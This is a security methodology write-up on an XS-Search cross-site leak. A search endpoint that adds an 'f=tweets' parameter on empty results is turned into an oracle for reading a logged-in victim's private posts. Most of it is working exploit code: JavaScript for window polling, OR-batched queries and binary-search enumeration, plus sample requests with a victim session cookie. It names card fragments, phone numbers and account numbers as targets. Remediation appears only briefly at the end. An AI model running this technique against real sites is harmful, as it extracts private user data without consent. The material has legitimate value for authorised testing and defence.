# XS-Search via Search Endpoint URL Parameter Change Oracle

**Severity**: P3 — Private content enumeration via search oracle

## Overview

Search endpoints adding/removing URL parameters on empty results (e.g., `f=tweets`) → observable cross-origin via `window.location.href` polling when attacker holds window reference. OR operator batching (50 terms/request) + binary search = enumerate arbitrary tokenizable content from private data in ~300 requests. Requires victim to be authenticated during attack.

## Indicators of Vulnerability

- Search endpoint changes URL on empty vs. non-empty results (adds/removes param, changes path)
- Search accepts user-scoping param (`from:<username>`, `user:`, `author:`) for private account
- URL change cross-origin readable: attacker retains `window` reference; reads `window.location.href` or listens for `onhashchange`/`popstate`
- No `Cross-Origin-Opener-Policy: same-origin` → opener retains window reference across navigations
- No CSRF token or SameSite restriction on search → cross-origin query via `window.open`

## Exploitation Methodology

### Step 1: ID URL parameter change oracle

Manually test with results vs. no-results queries:

```
# Results found:
GET /search?q=known_word+from%3Avictim_username&src=typd HTTP/1.1
Host: search.target.example.com
→ Final URL: /search?q=known_word+from%3Avictim_username&src=typd (unchanged)

# No results:
GET /search?q=zzz_nonexistent+from%3Avictim_username&src=typd HTTP/1.1
→ Final URL: /search?f=tweets&q=zzz_nonexistent+from%3Avictim_username&src=typd (f=tweets added)
```

`f=tweets` in final URL = oracle signal for empty results.

### Step 2: Confirm cross-origin URL observability

```javascript
async function probe(query) {
    const searchURL = 'https://search.target.example.com/search?q='
                    + encodeURIComponent(query)
                    + '&src=typd';
    const w = window.open(searchURL);

    await sleep(3000);

    let finalURL;
    try {
        finalURL = w.location.href;
    } catch (e) {
        finalURL = null;
    }
    w.close();
    return finalURL;
}

// finalURL contains 'f=tweets' → no results → term NOT in private content
// finalURL lacks 'f=tweets' → results found → term IS in private content
```

### Step 3: OR operator batching for efficiency

```javascript
function buildBatchQuery(terms, username) {
    return terms.join(' OR ') + ' from:' + username;
}

async function batchProbe(termBatch, username) {
    const query = buildBatchQuery(termBatch, username);
    const url = await probe(query);
    const hasResults = url && !url.includes('f=tweets');
    return hasResults; // true = at least one term present
}
```

50 terms per request → ~200 requests for full 4-digit (0000–9999) enumeration.

### Step 4: Binary search within matched batches

```javascript
async function binarySearch(candidates, username) {
    if (candidates.length === 0) return [];
    if (candidates.length === 1) {
        const hit = await batchProbe(candidates, username);
        return hit ? candidates : [];
    }

    const mid = Math.floor(candidates.length / 2);
    const left = candidates.slice(0, mid);
    const right = candidates.slice(mid);

    const results = [];
    if (await batchProbe(left, username)) {
        results.push(...await binarySearch(left, username));
    }
    if (await batchProbe(right, username)) {
        results.push(...await binarySearch(right, username));
    }
    return results;
}
```

### Step 5: Enumerate target content

```javascript
// Example: enumerate which 4-digit numbers appear in private content
const candidates = Array.from({length: 10000}, (_, i) => String(i).padStart(4, '0'));
const matches = await binarySearch(candidates, 'victim_username');
console.log('Confirmed terms in private content:', matches);
// ~300 requests total for full 4-digit enumeration
// Extends to: credit card fragments, phone segments, keywords, usernames, hashtags, dates
```

## Example Requests and Responses

### Results-found case

```
GET /search?q=1234+OR+1235+OR+1236+from%3Avictim_username&src=typd HTTP/1.1
Host: search.target.example.com
Cookie: session=<victim_session>

Final URL: https://search.target.example.com/search?q=1234+OR+1235+OR+1236+from%3Avictim_username&src=typd
```

Unchanged URL → at least one of `1234`, `1235`, `1236` in victim's private content.

### No-results case

```
GET /search?q=9876+OR+9877+OR+9878+from%3Avictim_username&src=typd HTTP/1.1
Host: search.target.example.com
Cookie: session=<victim_session>

Final URL: https://search.target.example.com/search?f=tweets&q=9876+OR+9877+OR+9878+from%3Avictim_username&src=typd
```

`f=tweets` added → none of probed terms in private content.

## Validation and Impact Demonstration

1. Log in as test user with known private content containing "canary1234".
2. From attacker page (no target session), open search for `canary1234 from:test_username`.
3. After load, read `window.location.href` → no `f=tweets` → term found.
4. Repeat with absent term → `f=tweets` present.
5. Document request count for known candidate set to prove practical exploitability.

**What this enables:**
- Extract words, numbers, phrases from private user content
- Reconstruct sensitive tokenizable values (credit card fragments, phone segments, bank account numbers)
- Enumerate mentioned usernames, hashtags, URLs, timestamps from private accounts

## Key Takeaways

- Any observable URL diff (single added parameter) between result states = binary XS-Leak oracle when attacker holds cross-origin window reference.
- OR operator batching: 50+ candidates per request dramatically reduces total request budget.
- `window.length` vs. URL polling: both require cross-origin window reference → broken by `Cross-Origin-Opener-Policy: same-origin`.
- Remediation: normalize search URLs regardless of result count (remove conditional param change); `COOP: same-origin`; rate-limit authenticated search.
- Oracle is session-scoped — no signal for unauthenticated visitors.
